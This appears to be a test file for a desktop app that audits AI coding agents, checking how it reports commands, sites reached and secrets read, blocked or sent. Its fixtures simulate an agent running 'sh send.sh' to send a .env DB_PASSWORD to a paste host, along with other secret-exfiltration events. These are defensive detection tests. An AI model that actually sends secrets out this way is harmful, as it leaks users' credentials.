        { t: 2e9, pid: 5, do: "args", args: ["sh", "send.sh"] },
        {
          t: 3e9,
          pid: 5,
          do: "may_send",
          to: "192.0.2.1:443",
          host: "paste.test",
          holds: ["/p/.env"],
          secrets: [{ name: "DB_PASSWORD", from: "/p/.env", line: 3 }],
        },
      ]),
    ],
  };
  await show();
  const box = within(await screen.findByRole("region", { name: "Secrets" }));
  expect(box.queryByText(/sent out/)).toBeNull();
  const line = box.getByRole("button", { name: /^1 secret may have been sent/ });
  expect(line).toHaveTextContent("DB_PASSWORD from .env to paste.test");
  await userEvent.click(line);
  expect(box.getByText(/could not be read, so this is not certain/)).toBeInTheDocument();
  expect(box.getByText("sh send.sh")).toBeInTheDocument();
  expect(screen.getByText(/May have sent a secret from .env to paste.test/)).toBeInTheDocument();
});

test("a program that was kept from a secret is not told as the one that kept it", async () => {
  recordings = [
    { ...complete, id: "rec_b", secret_others: [{ by: "Shop", reads: [], tries: ["/p/a.env"], blocks: ["/p/b.env"] }] },
  ];
  states = { "/p/a.env": { now: "exposed", pages: [8] }, "/p/b.env": { now: "exposed", pages: [9] } };
  await show();
  const list = within(await screen.findByRole("list", { name: "Still exposed" }));
  expect(list.getByText("Denied to Shop")).toBeInTheDocument();
  expect(list.getByText("Blocked for Shop")).toBeInTheDocument();
});

test("what an app read that the agent installed has a line of its own, and files of one name say where they are", async () => {
  const app = "/Applications/Shop.app/Contents/MacOS/shop-desktop";
  const files = ["/home/dana/work/clients/acme/services/api/.env", "/home/dana/site/.env"];
  recordings = [
    {
      ...complete,
      id: "rec_o",
      secret_reads: ["/home/dana/invoices/.env"],
      secret_others: [{ by: "Shop", reads: files, tries: [], blocks: [] }],
    },
  ];
  const s = 1e9;
  const read = { do: "secret_read", linked: true, program: "shop-desktop" };
  bodies = {
    rec_o: [
      jsonl([
        { t: s, pid: 1, do: "recording", agent: "Codex", platform: "macos", version: "0" },
        { t: 2 * s, pid: 1, do: "start", child: 5 },
        { t: 2 * s, pid: 5, do: "args", args: ["cat", ".env"] },
        { t: 2 * s, pid: 5, do: "secret_read", path: "/home/dana/invoices/.env", program: "cat" },
        { t: 3 * s, pid: 9, do: "picked_up", linked: true, path: app, written_by: 5, program: app, followed: true },
        ...files.map((path) => ({ t: 4 * s, pid: 9, ...read, path })),
      ]),
    ],
  };
  render(<Window />);
  const row = (await cards())[0]!;
  expect(amounts(row)).toEqual(["1 secret read by the agent", "2 secrets used by programs the agent installed"]);
  await openRow(0);
  const box = await screen.findByRole("region", { name: "Secrets" });
  const kinds = within(box).getAllByRole("button");
  expect(kinds.map((l) => l.textContent)).toEqual([
    "1 secret read.env",
    "2 secrets read by Shopwhich the agent installed",
  ]);
  await userEvent.click(kinds[1]!);
  const list = within(within(box).getByRole("list", { name: "Read by Shop" }));
  expect(list.getAllByRole("button").map((b) => b.textContent)).toEqual([".env…/acme/services/api", ".env~/site"]);
});

test("a secret that went to a program of this computer is not told as one that was sent", async () => {
  recordings = [{ ...complete, id: "rec_n" }];
  const s = 1e9;
  const sent = (t: number, name: string) => ({
    t: t * s,
    pid: 5,
    do: "content",
    of: "sent",
    name,
    bytes: 9,
    text: `to ${t}`,
    holds: ["/p/.env"],
  });
  bodies = {
    rec_n: [
      jsonl([
        { t: s, pid: 1, do: "recording", agent: "Codex", platform: "macos", version: "0" },
        { t: 2 * s, pid: 1, do: "start", child: 5 },
        { t: 2 * s, pid: 5, do: "args", args: ["cargo", "test"] },
        sent(3, "127.0.0.1:4566"),
        sent(4, "db.test:80 (::1)"),
        sent(6, "localhost:3000"),
        // The name is what the program says. The address is not this computer's.
        sent(5, "127.0.0.1:80 (192.0.2.1)"),
      ]),
    ],
  };
  await show();
  const box = await screen.findByRole("region", { name: "Secrets" });
  expect(within(box).getAllByRole("button")).toHaveLength(1);
  expect(box).toHaveTextContent("1 secret was sent out");
  expect(within(box).getByRole("list", { name: "Sent out" })).toHaveTextContent("/p/.envto 192.0.2.1Sent once");
  const timeline = screen.getByRole("list", { name: "What the agent did" });
  await userEvent.click(within(timeline).getAllByRole("button")[0]!);
  await userEvent.click(within(timeline).getByRole("button", { name: "Show every action" }));
  expect(timeline).toHaveTextContent("Sent to 127.0.0.1:4566, 9 bytes");
  expect(timeline).not.toHaveTextContent("127.0.0.1:4566, 9 bytes, with a secret");
});

const listed = [
  { t: 100e9, pid: 1, do: "start", child: 5 },
  { t: 100e9, pid: 5, do: "args", args: ["ls"] },
  { t: 100e9, pid: 5, do: "open_write", path: "/p/a" },
  { t: 100e9, pid: 5, do: "connect", to: "127.0.0.1:3199", proto: "tcp" },
];
test("while older actions are not loaded, the figures are those of the whole recording", async () => {
  recordings = [Object.assign({ ...complete, files: 87, files_read: 1204, sites: 4 }, { lost: 12 })];
  // The older page cannot be read now.
  bodies = { rec_1: [jsonl([JSON.parse(begin)]), jsonl(listed)] };
  pageFails = true;
  await show();
  const summary = await screen.findByRole("group", { name: "Summary" });
  expect(summary).toHaveTextContent("87 files changed");
  expect(summary).toHaveTextContent("4 sites reached");
  expect(summary).toHaveTextContent("1,204 files read");
  // Nobody can do anything about those.
  expect(summary).not.toHaveTextContent(/missing/);
  expect(summary).not.toHaveTextContent("command");
});

test("the commands of the whole recording are told in the list and on its page", async () => {
  recordings = [Object.assign({ ...complete, files: 87, sites: 4 }, { commands: 1204 })];
  bodies = { rec_1: [jsonl([JSON.parse(begin)]), jsonl(listed)] };
  pageFails = true;
  render(<Window />);
  expect(cell((await cards())[0]!, "Activity")).toHaveTextContent(/^1,204 commands87 files, 4 sites$/);
  await openRow(0);
  expect(await screen.findByRole("group", { name: "Summary" })).toHaveTextContent("1,204 commands");
});

test("this computer is not among the sites that were reached", async () => {
  recordings = [complete];
  bodies = { rec_1: [jsonl([JSON.parse(begin), ...listed])] };
  await show();
  const whole = await screen.findByRole("group", { name: "Summary" });
  expect(whole).toHaveTextContent("1 command");
  expect(whole).toHaveTextContent("1 file changed");
  expect(whole).toHaveTextContent("0 sites reached");
});

test("a call that is told again where a long recording goes on is one step", async () => {
  const s = 1e9;
  const talk = { conversation: { body: "s", count: 1 } };
  const told = (t: number, what: string, more = {}) => ({
    t: t * s,
    pid: 90,
    do: what,
    agent: "codex",
    session: "s",
    id: "a",
    tool: "Bash",
    ...more,
  });
  const asks = { asks: ["make all"] };
  recordings = [
    { ...complete, ...talk, id: "rec_b", began_at: "2026-12-26T10:35:12Z", last_at: "2026-12-26T10:36:00Z" },
    { ...complete, ...talk, id: "rec_a" },
  ];
  bodies = {
    rec_a: [jsonl([JSON.parse(begin), told(3, "call", asks)])],
    rec_b: [
      jsonl([
        JSON.parse(begin),
        told(3, "call", asks),
        { t: 3 * s, pid: 1, do: "start", child: 5 },
        { t: 3 * s, pid: 5, do: "args", args: ["make", "all"] },
        told(4, "answer"),
      ]),
    ],
  };
  await show();
  const timeline = await screen.findByRole("list", { name: "What the agent did" });
  await waitFor(() => expect(within(timeline).getAllByText("Codex started")).toHaveLength(2));
  expect(within(timeline).getByText("Ran make all")).toBeInTheDocument();
  expect(timeline).not.toHaveTextContent("Used Bash");
});

test("an agent that was only opened is not in the list until it is asked for", async () => {
  const opened = { ...complete, files: 0, calls: 0, last_at: "2026-12-26T10:00:04Z" };
  recordings = [
    { ...opened, id: "rec_a" },
    { ...complete, id: "rec_b", calls: 3 },
    // Each of these did something, or nobody counted.
    { ...opened, id: "rec_c", files: 2 },
    { ...opened, id: "rec_d", secret_reads: ["/p/.env"] },
    { ...opened, id: "rec_e", calls: undefined },
  ];
  render(<Page go={() => {}} />);
  expect(await cards()).toHaveLength(4);
  await userEvent.click(screen.getByRole("button", { name: "Show 1 in which nothing was done" }));
  expect(await cards()).toHaveLength(5);
});

test("a recording that went on in a new file is one, and a folder that waits for work is no project", async () => {
  const talk = { conversation: { body: "one", count: 1 }, folder: "/private/tmp/claude/spare-1a2b" };
  recordings = [
    { ...complete, ...talk, id: "rec_b", began_at: "2026-12-26T12:59:58Z", last_at: "2026-12-26T13:30:00Z" },
    { ...complete, id: "rec_m", began_at: "2026-12-26T11:00:00Z", last_at: "2026-12-26T11:10:00Z" },
    { ...complete, ...talk, id: "rec_a", began_at: "2026-12-26T10:00:00Z", last_at: "2026-12-26T13:00:00Z" },
  ];
  render(<Page go={() => {}} />);
  const items = await cards();
  expect(items).toHaveLength(2);
  expect(items[0]).toHaveTextContent("Codex");
  expect(items[0]).toHaveTextContent("3h 30m");
  expect(items[0]).not.toHaveTextContent("spare");
});

test("a recording that only the server has tells the files it read once all of it is loaded", async () => {
  const opened = (t: number, path: string) => ({ t: t * 1e9, pid: 3, do: "read", path });
  const some = [
    { t: 1e9, pid: 1, do: "start", child: 3 },
    { t: 1e9, pid: 3, do: "args", args: ["make"] },
    opened(2, "/p/a.ts"),
    opened(2, "/p/a.ts"),
    opened(2, "/p/b.ts"),
    opened(2, "/usr/lib/c.so"),
    opened(2, "/p/.git/HEAD"),
  ];
  recordings = [complete];
  bodies = { rec_1: [jsonl([JSON.parse(begin)]), jsonl(some)] };
  pageFails = true;
  await show();
  const summary = await screen.findByRole("group", { name: "Summary" });
  expect(summary).not.toHaveTextContent("read");
  pageFails = false;
  await userEvent.click(screen.getByRole("button", { name: "Load more" }));
  await waitFor(() => expect(summary).toHaveTextContent("2 files read"));
});

test("a key that the list does not have leads to the list", async () => {
  const go = vi.fn();
  recordings = [{ ...complete, id: "rec_b", secret_blocks: ["/p/.env"] }];
  states = { "/p/.env": { now: "exposed", pages: [8, 9] } };
  findings = { folders: [], findings: [], resolved: [] };
  await show(go);
  const box = await screen.findByRole("region", { name: "Secrets" });
  await userEvent.click(await within(box).findByRole("button", { name: "Fix .env" }));
  expect(go).toHaveBeenCalledWith("findings");
});

test("another page leads to one recording, also when it is far down the list", async () => {
  recordings = many(250);
  olderFails = true;
  const { unmount } = render(<Window at="recordings/rec_n230" />);
  expect(await screen.findByText("That recording could not be loaded")).toBeVisible();
  olderFails = false;
  await userEvent.click(screen.getByRole("button", { name: "Try again" }));
  expect(await screen.findByRole("heading", { level: 1, name: "work-230" })).toBeVisible();
  expect(asked).toEqual(["rec_n199"]);
  unmount();
  render(<Window at="recordings/rec_gone" />);
  expect(await screen.findByText("That recording is no longer on this computer")).toBeVisible();
  await userEvent.click(screen.getByRole("button", { name: "Back to recordings" }));
  expect(await cards()).toHaveLength(25);
});

test("an open recording says when it was created, when it last changed and how long the agent worked", async () => {
  vi.useFakeTimers({ toFake: ["Date", "setInterval", "clearInterval"], now: Date.parse("2026-12-27T09:05:00Z") });
  try {
    const began_at = "2026-12-27T07:40:51Z";
    recordings = [
      { ...running, open: true, working: true, began_at, last_at: "2026-12-27T09:04:30Z" },
      // One that does not say whether it works, on a computer that is four minutes behind.
      { ...running, id: "rec_late", open: true, behind: 240_000, began_at, last_at: "2026-12-27T09:00:51Z" },
      { ...complete, id: "rec_old", last_at: "2026-12-26T10:16:05Z" },
      { ...complete, id: "rec_year", began_at: "2025-12-28T10:00:00Z", last_at: "2025-12-28T10:00:08Z" },
    ];
    const said = () => screen.getAllByRole("term").map((t) => `${t.textContent}: ${t.nextElementSibling!.textContent}`);
    const { unmount } = render(<Window at="recordings/rec_4" />);
    await screen.findByText("Created");
    expect(said()).toEqual(["Created: 1h ago", "Last update: just now", "Duration: 1h 24m 09s", "Status: Running"]);
    act(() => void vi.advanceTimersByTime(3000));
    expect(said()[2]).toBe("Duration: 1h 24m 12s");
    unmount();

    const behind = render(<Window at="recordings/rec_late" />);
    await screen.findByText("Created");
    expect(said().slice(2)).toEqual(["Duration: 1h 24m 12s", "Status: Running"]);
    behind.unmount();

    const old = render(<Window at="recordings/rec_old" />);
    await screen.findByText("Created");
    // Within a day it is how long ago, and before that the date. What is finished does not count on.
    expect(said()).toEqual(["Created: 23h ago", "Last update: 22h ago", "Duration: 16m 05s", "Status: Finished"]);
    act(() => void vi.advanceTimersByTime(90 * 60_000));
    expect(said()[0]).toMatch(/^Created: Dec 26, \d+:00 [AP]M$/);
    expect(said()[2]).toBe("Duration: 16m 05s");
    old.unmount();

    render(<Window at="recordings/rec_year" />);
    await screen.findByText("Created");
    expect(said()[0]).toMatch(/^Created: Dec 28, 2025, \d+:00 [AP]M$/);
    expect(said()[2]).toBe("Duration: 8s");
  } finally {
    vi.useRealTimers();
  }
});

test("a computer that is behind says by how much, until it caught up", async () => {
  late = 4;
  recordings = [{ ...running, open: true }, complete];
  here = { state: "on", current: true, id: null, sends: false, blocks: null };
  const { unmount } = render(<Page go={() => {}} />);
  const note = async () => (await screen.findByText(/^This computer is overloaded/)).closest('[role="status"]');
  expect(await note()).toHaveTextContent("This computer is overloaded, so updates arrive about 4 minutes late.");
  late = 1;
  await tell("live", ["recordings"]);
  await waitFor(async () => expect(await note()).toHaveTextContent("arrive about a minute late."));
  late = 0;
  await tell("live", ["recordings"]);
  await waitFor(() => expect(screen.queryByText(/^This computer is overloaded/)).not.toBeInTheDocument());
  unmount();

  late = 4;
  const open = render(<Window at="recordings/rec_4" />);
  expect(await note()).toBeVisible();
  open.unmount();
  // Nothing more comes of a finished one.
  render(<Window at="recordings/rec_1" />);
  await screen.findByText("Created");
  expect(screen.queryByText(/^This computer is overloaded/)).not.toBeInTheDocument();
});

test("the note goes with the recorder", async () => {
  vi.useFakeTimers({ toFake: ["Date", "setInterval", "clearInterval"] });
  try {
    const text = /^This computer is overloaded/;
    late = 4;
    recordings = [{ ...running, open: true }];
    const open = render(<Window at="recordings/rec_4" />);
    expect(await screen.findByText(text)).toBeVisible();
    // It was stopped, which the app tells.
    late = null;
    await tell("live", ["recordings"]);
    await waitFor(() => expect(screen.queryByText(text)).not.toBeInTheDocument());
    open.unmount();

    // It is off, whatever was heard last.
    late = 4;
    here = { state: "off", current: true, id: null, sends: null, blocks: null };
    render(<Page go={() => {}} />);
    await screen.findByText("Allow Agent Audit to record this computer");
    expect(screen.queryByText(text)).not.toBeInTheDocument();
  } finally {
    vi.useRealTimers();
  }
});

test("a recorder from before it could say how late it is shows no note", async () => {
  late = undefined;
  render(<Page go={() => {}} />);
  await cards();
  expect(screen.queryByText(/^This computer is overloaded/)).not.toBeInTheDocument();
});

test("a Hebrew title and request read from right to left, and what is around them does not", async () => {
  const title = "מיקום Argo תחת pi api";
  const request = "תבדוק למה ה-build נכשל";
  recordings = [{ ...complete, title }, changed];
  bodies = {
    rec_1: [
      jsonl([
        { t: 1, pid: 1, do: "recording", agent: "Codex", platform: "linux", version: "0" },
        { t: 2, pid: 1, do: "args", args: ["codex", "exec", request] },
        { t: 1_000_000, pid: 1, do: "start", child: 5 },
        { t: 1_100_000, pid: 5, do: "args", args: ["make", "build"] },
      ]),
    ],
  };
  render(<Window />);
  await cards();
  expect(screen.getByRole("button", { name: title })).toHaveAttribute("dir", "rtl");
  expect(within((await cards())[1]!).getAllByRole("button")[0]).toHaveAttribute("dir", "ltr");
  await userEvent.click(screen.getByRole("button", { name: title }));
  const heading = await screen.findByRole("heading", { name: title });
  expect(within(heading).getByText(title)).toHaveAttribute("dir", "rtl");
  expect(heading.closest("[dir]")).toBeNull();
  expect((await screen.findByText(request)).closest("[dir]")).toHaveAttribute("dir", "rtl");
});

test("a recording that cannot be asked for says why", async () => {
  listFails = true;
  render(<Window at="recordings/rec_1" />);
  expect(await screen.findByText("the recorder is unreachable")).toBeInTheDocument();
});

test("a press anywhere on a row opens it, but not on what does something of its own", async () => {
  recordings = [complete];
  const go = vi.fn();
  render(<Page go={go} />);
  const [row] = await cards();
  await userEvent.click(cell(row!, "Last update").querySelector("button")!);
  expect(go).not.toHaveBeenCalled();
  await userEvent.click(cell(row!, "Status"));
  expect(go.mock.calls).toEqual([["recordings/rec_1"]]);
});

test("a recording that began since the last visit is opened too", async () => {
  recordings = [complete];
  const { unmount } = render(<Page go={() => {}} />);
  await cards();
  unmount();
  recordings = [{ ...complete, id: "rec_new", folder: "/home/dana/new" }, complete];
  render(<Window at="recordings/rec_new" />);
  expect(await screen.findByRole("heading", { level: 1, name: "new" })).toBeVisible();
});

test("a recording without secrets has no such section", async () => {
  recordings = [changed];
  bodies = { rec_2: [step(1, "one")] };
  await show();
  await screen.findByRole("button", { name: "Ran one" });
  expect(screen.queryByRole("region", { name: "Secrets" })).not.toBeInTheDocument();
});

const blocked = (t: number, path: string) => ({ t, pid: 1, do: "secret_read", path, refused: true, by: "Locksmith" });
const started = { t: 1, pid: 1, do: "recording", agent: "Codex", platform: "linux", version: "0" };

test("opening a secret loads what happened to it, however far back it is", async () => {
  recordings = [{ ...complete, id: "rec_b", secret_blocks: ["/p/.env"] }];
  bodies = {
    rec_b: [
      jsonl([started, blocked(1e9, "/p/.env")]),
      step(2, "two", long),
      step(3, "three", long),
      step(4, "four", long),
    ],
  };
  await show();
  const box = await screen.findByRole("region", { name: "Secrets" });
  // Nothing more is read until the user opens it.
  await screen.findByRole("button", { name: "Load more" });
  await userEvent.click(within(box).getByRole("button", { name: /^1 secret blocked/ }));
  expect(await within(box).findAllByText("The agent itself")).toHaveLength(1);
  expect(within(box).queryByText("Loading details…")).not.toBeInTheDocument();
  // The only one is not named again on a line of its own, but where it is is told.
  expect(within(box).queryByRole("button", { name: /^\.env/ })).not.toBeInTheDocument();
  expect(box).toHaveTextContent("/p/.env");
  expect(within(box).getByRole("list", { name: "Commands" })).toHaveTextContent(/\d:\d\d:\d\d/);
});

test("a read that failed before a secret was opened does not keep its details away", async () => {
  recordings = [{ ...complete, id: "rec_b", secret_blocks: ["/p/.env"] }];
  bodies = { rec_b: [jsonl([started, blocked(1e9, "/p/.env")]), step(2, "two", long)] };
  await show();
  const box = await screen.findByRole("region", { name: "Secrets" });
  pageFails = true;
  await userEvent.click(await screen.findByRole("button", { name: "Load more" }));
  expect(await screen.findByText("the server is busy")).toBeInTheDocument();
  pageFails = false;
  await userEvent.click(within(box).getByRole("button", { name: /^1 secret blocked/ }));
  expect(await within(box).findByText("The agent itself")).toBeInTheDocument();
});

test("a secret whose details cannot be loaded says so, and one the recording does not tell of ends", async () => {
  recordings = [{ ...complete, id: "rec_b", secret_blocks: ["/p/.env"] }];
  bodies = { rec_b: [jsonl([started]), step(2, "two", long), step(3, "three", long)] };
  await show();
  const box = await screen.findByRole("region", { name: "Secrets" });
  await screen.findByRole("button", { name: "Load more" });
  pageFails = true;
  await userEvent.click(within(box).getByRole("button", { name: /^1 secret blocked/ }));
  expect(await within(box).findByText("The details could not be loaded.")).toBeInTheDocument();
  pageFails = false;
  await userEvent.click(within(box).getByRole("button", { name: "Try again" }));
  expect(await within(box).findByText("The recording does not say which command it was.")).toBeInTheDocument();
});

test("the Secrets filter shows only the recordings in which something was blocked", async () => {
  recordings = [
    complete,
    { ...complete, id: "rec_r", secret_reads: ["/p/.env"] },
    { ...complete, id: "rec_b", secret_blocks: ["/p/key.pem"] },
  ];
  render(<Page go={() => {}} />);
  expect(await cards()).toHaveLength(3);
  await userEvent.click(screen.getByRole("button", { name: /^Filter/ }));
  await userEvent.click(await screen.findByRole("radio", { name: "Blocked" }));
  await waitFor(() => expect(screen.getByText("1 recording matches")).toBeInTheDocument());
  expect(amounts((await cards())[0]!)).toEqual(["1 secret blocked by Locksmith"]);
  expect(looked.at(-1)).toMatchObject({ secrets: "true" });
});

test("the sidebar number counts what needs a look, until it was opened", async () => {
  recordings = [
    complete,
    changed,
    { ...complete, id: "rec_r", name: "r.jsonl", secret_reads: ["/p/.env"] },
    { ...complete, id: "rec_t", name: "t.jsonl", secret_tries: ["/p/.env"] },
  ];
  localStorage.setItem("locksmith.recordings.seen", "not json");
  const { result } = renderHook(() => useCount());
  await waitFor(() => expect(result.current).toBe(3));
  expect(localStorage.getItem("locksmith.recordings.seen")).toBeNull();
  const { unmount } = render(<Window />);
  await cards();
  expect(result.current).toBe(3);
  await openRow(2);
  await waitFor(() => expect(result.current).toBe(2));
  unmount();
  // More of it is new again.
  recordings = recordings.map((r) => (r.id === "rec_r" ? { ...r, secret_reads: ["/p/.env", "/p/key.pem"] } : r));
  window.dispatchEvent(new Event("focus"));
  await waitFor(() => expect(result.current).toBe(3));
});

test("what was looked at before the app had a database stays looked at", async () => {
  recordings = [changed, { ...complete, id: "rec_r", secret_reads: ["/p/.env"] }];
  const { unmount } = render(<Window />);
  await openRow(1);
  await waitFor(() => expect(marks).toHaveLength(1));
  unmount();
  localStorage.setItem("locksmith.recordings.seen", JSON.stringify(marks));
  marks = [];
  marksFail = true;
  const { result } = renderHook(() => useCount());
  await new Promise((r) => setTimeout(r, 10));
  // They stay where they are until they are saved.
  expect(localStorage.getItem("locksmith.recordings.seen")).not.toBeNull();
  marksFail = false;
  window.dispatchEvent(new Event("focus"));
  await waitFor(() => expect(result.current).toBe(1));
  expect(marks).toHaveLength(1);
  expect(localStorage.getItem("locksmith.recordings.seen")).toBeNull();
});

test("the sidebar shows no number when nothing was changed", async () => {
  recordings = [complete];
  const { result } = renderHook(() => useCount());
  // Let the read settle, then confirm it stays undefined rather than 0.
  await new Promise((r) => setTimeout(r, 10));
  expect(result.current).toBeUndefined();
});

const search = (words: string) => userEvent.type(screen.getByRole("searchbox", { name: "Search recordings" }), words);
const site = (body: string, times: number) => ({ kind: "site", body, times });

test("one search goes over every recording, and shows what it found in each and only that when opened", async () => {
  const s = 1e9;
  const run = (pid: number, t: number, args: string[], host?: string) => [
    { t: t * s, pid: 1, do: "start", child: pid },
    { t: t * s, pid, do: "args", args },
    ...(host ? [{ t: t * s, pid, do: "connect", to: "192.0.2.1:443", proto: "tcp", host }] : []),
    { t: t * s + 1, pid, do: "end", code: 0 },
  ];
  bodies = {
    rec_1: [
      jsonl([
        JSON.parse(begin),
        ...run(5, 2, ["git", "push"], "github.com"),
        ...run(6, 3, ["ls"]),
        ...run(7, 4, ["gh", "api"], "api.github.com"),
      ]),
    ],
  };
  render(<Window />);
  await cards();
  expect(screen.queryByRole("status")).not.toBeInTheDocument();
  found = [
    { ...complete, matches: [site("github.com", 2), site("api.github.com", 1)] },
    { ...cut, matches: [site("api.github.com", 1)] },
  ];
  await search("github");
  expect(await screen.findByText("2 recordings match")).toBeInTheDocument();
  // Asked once, not for every letter.
  expect(looked).toEqual([{ q: "github" }]);
  const items = await cards();
  expect(items[0]).toHaveTextContent("github.com, 2 times");
  expect(items[1]).toHaveTextContent("api.github.com, once");
  await openRow(0);
  await screen.findByRole("list", { name: "What the agent did" });
  const timeline = () => screen.getByRole("list", { name: "What the agent did" });
  expect(
    within(timeline())
      .getAllByRole("button")
      .map((b) => b.textContent),
  ).toEqual(["Ran gh api", "Ran git push"]);
  await userEvent.click(screen.getByRole("button", { name: "Show everything" }));
  expect(timeline()).toHaveTextContent("Codex started");
  expect(screen.getByText("Newest first")).toBeInTheDocument();
  // The search is still there.
  await back();
  expect(await screen.findByText("2 recordings match")).toBeInTheDocument();
  expect(screen.getByRole("searchbox", { name: "Search recordings" })).toHaveValue("github");
});

test("filters are asked of the server together, and all of them can be cleared", async () => {
  render(<Page go={() => {}} />);
  await cards();
  found = [];
  await userEvent.click(screen.getByRole("button", { name: /^Filter/ }));
  for (const box of ["Reached a site", "Failed", "Codex", "invoices"])
    await userEvent.click(await screen.findByRole("checkbox", { name: box }));
  await userEvent.click(screen.getByRole("radio", { name: "Last 7 days" }));
  expect(await screen.findByText("No recording matches")).toBeInTheDocument();
  await waitFor(() => expect(looked.at(-1)).toMatchObject({ did: "site,failed", agent: "Codex", project: "invoices" }));
  const days = (Date.now() - Date.parse(looked.at(-1)!.since!)) / 86_400_000;
  expect(Math.round(days)).toBe(7);
  await userEvent.keyboard("{Escape}");
  await userEvent.click(screen.getByRole("button", { name: "Clear filters" }));
  await waitFor(async () => expect(await cards()).toHaveLength(2));
});

test("what matches further back is loaded by itself, and a project's name shows all of its recording", async () => {
  bodies = { rec_1: [step(1, "one"), step(2, "two"), step(3, "three", long)], rec_3: [step(1, "one")] };
  render(<Window />);
  await cards();
  found = [{ ...complete, matches: [{ kind: "command", body: "one", times: 1 }] }, { ...cut }];
  await search("one");
  await screen.findByText("2 recordings match");
  await openRow(0);
  expect(await screen.findByRole("button", { name: "Ran one" })).toBeInTheDocument();
  expect(screen.queryByRole("button", { name: /three/ })).not.toBeInTheDocument();
  await back();
  await openRow(1);
  await screen.findByRole("button", { name: "Ran one" });
  expect(screen.queryByRole("button", { name: "Show everything" })).not.toBeInTheDocument();
});

test("when the timeline has nothing that matches it says so, with a way to everything", async () => {
  render(<Window />);
  await cards();
  found = [{ ...complete, matches: [site("gone.test", 1)] }];
  await search("gone");
  await screen.findByText("1 recording matches");
  await openRow(0);
  expect(await screen.findByText("Nothing in the timeline matches.")).toBeInTheDocument();
  await userEvent.click(screen.getByRole("button", { name: "Show everything" }));
  expect(await screen.findByRole("list", { name: "What the agent did" })).toHaveTextContent("Codex started");
});

test("Home gets what was recorded, with the agents by the names the app has for them", async () => {
  const run = { id: "a", folder: "/p", began: 1, last: 2, secrets: [] };
  let all: unknown = [
    { ...run, agent: "Copilot" },
    { ...run, agent: "Codex" },
  ];
  mockApp((command: string) => (command === "plugin:recordings|recorded_here" ? all : null));
  expect((await recorded())!.map((r) => r.agent)).toEqual(["GitHub Copilot", "Codex"]);
  all = null; // nothing records here
  expect(await recorded()).toBeNull();
});

test("a recording is called what the agent calls the conversation, and the agent is told by its icon", async () => {
  const talk = { body: "c1", count: 1 };
  recordings = [
    { ...complete, title: "Fix the invoice totals", conversation: talk },
    {
      ...complete,
      id: "rec_0",
      name: "b.jsonl",
      conversation: talk,
      began_at: "2026-12-26T09:00:00Z",
      last_at: "2026-12-26T09:10:00Z",
    },
    { ...complete, id: "rec_5", folder: "/home/dana/site", title: null },
    { ...complete, id: "rec_6", folder: "/home/dana/tool", agent: "Homemade" },
  ];
  render(<Window />);
  const names = (await cards()).map((r) => cell(r, "Recording"));
  expect(names.map((n) => n.querySelector("button")!.textContent)).toEqual(["Fix the invoice totals", "site", "tool"]);
  expect(names[0]).toHaveTextContent(/invoices$/);
  // Read aloud, and seen where the icon does not say it.
  expect(
    within(names[1]!)
      .getAllByText("Codex")
      .map((x) => x.className),
  ).toEqual(["sr-only"]);
  expect(within(names[2]!).getAllByText("Homemade")).toHaveLength(2);
  await openRow(0);
  expect(await screen.findByRole("heading", { level: 1, name: "Fix the invoice totals" })).toBeInTheDocument();
});

test("the sites reached are named in a tooltip, with the keyboard too", async () => {
  const to = (host: string, t = 7) => ({ t: t * 1e6, pid: 5, do: "connect", to: "192.0.2.1:443", host });
  bodies.rec_1 = [`${body}\n${jsonl([to("a.test"), to("b.test"), to("b.test", 8)])}`];
  await show();
  const summary = within(await screen.findByRole("group", { name: "Summary" }));
  const sites = summary.getByRole("button", { name: /sites reached/ });
  act(() => sites.focus());
  const tip = await screen.findByRole("tooltip");
  expect(tip).toHaveTextContent(/b\.testa\.test/);
  const list = document.querySelector("[data-slot=tooltip-content] [data-list]")!;
  const scrollBy = vi.fn();
  list.scrollBy = scrollBy;
  await userEvent.keyboard("{ArrowDown}{ArrowUp}x");
  expect(scrollBy.mock.calls).toEqual([[{ top: 44 }], [{ top: -44 }]]);
  // A press does not shut it.
  await userEvent.click(sites);
  expect(screen.getByRole("tooltip")).toBeInTheDocument();
});

test("sites further back than what is loaded come from the list, and those it does not name are counted", async () => {
  recordings = [{ ...complete, sites: 5, site_names: ["far.test", "near.test"] }];
  bodies.rec_1 = [begin, ...Array.from({ length: 3 }, () => body)];
  olderFails = false;
  pageFails = true;
  await show();
  const summary = within(await screen.findByRole("group", { name: "Summary" }));
  act(() => summary.getByRole("button", { name: "5 sites reached" }).focus());
  expect(await screen.findByRole("tooltip")).toHaveTextContent("far.testnear.testand 3 more");
});

test("a secret read from a temporary file is told, also when the file is gone, and leads to no finding", async () => {
  const tmp = "/tmp/tmp.k3Jx81";
  recordings = [{ ...complete, secret_reads: [tmp, "/tmp/tmp.b"] }];
  const read = { pid: 5, do: "secret_read", program: "grep", temporary: true };
  bodies.rec_1 = [
    jsonl([
      { t: 1_000_000, pid: 1, do: "start", child: 5 },
      { t: 1_000_000, pid: 5, do: "args", args: ["grep", "KEY", tmp] },
      { t: 2_000_000, ...read, path: tmp },
      { t: 2_000_000, ...read, path: "/tmp/tmp.b" },
      { t: 3_000_000, pid: 5, do: "delete", path: tmp },
    ]),
  ];
  await show();
  const box = within(await screen.findByRole("region", { name: "Secrets" }));
  await userEvent.click(box.getByRole("button", { name: /^2 temporary files with secrets read/ }));
  const rows = within(box.getByRole("list", { name: "Temporary files: Read" }));
  expect(rows.getByRole("button", { name: /k3Jx81/ })).toHaveTextContent("tmp.k3Jx81/tmpDeleted");
  expect(rows.getByRole("button", { name: /tmp\.b/ })).toHaveTextContent(/^tmp\.b\/tmp$/);
  expect(box.queryByRole("button", { name: /finding|Fix/ })).toBeNull();
});

test("on this computer the details of a secret are found at once, without reading back to them", async () => {
  recordings = [{ ...complete, id: "rec_p", secret_reads: ["/p/.env", "/p/lost"] }];
  bodies = { rec_p: [step(1, "one"), step(2, "two"), step(3, "three", long)] };
  const read = { t: 2.1e9, pid: 2, do: "secret_read", path: "/p/.env", program: "node" };
  const asked: object[] = [];
  let answers = 0;
  about = (_, secret) => {
    asked.push(secret);
    if (++answers === 1) throw new Error("the recorder is busy");
    return { body: `${step(2, "node read.js")}\n${JSON.stringify(read)}\n`, next: 1, end: 9, start: { body: begin } };
  };
  await show();
  const box = within(await screen.findByRole("region", { name: "Secrets" }));
  await userEvent.click(box.getByRole("button", { name: /^2 .*read/i }));
  await userEvent.click(box.getByRole("button", { name: /^\.env/ }));
  await userEvent.click(await box.findByRole("button", { name: "Try again" }));
  const commands = await box.findByRole("list", { name: "Commands" });
  expect(commands).toHaveTextContent("node read.js");
  expect(asked[1]).toEqual({ kind: "read", what: "/p/.env" });
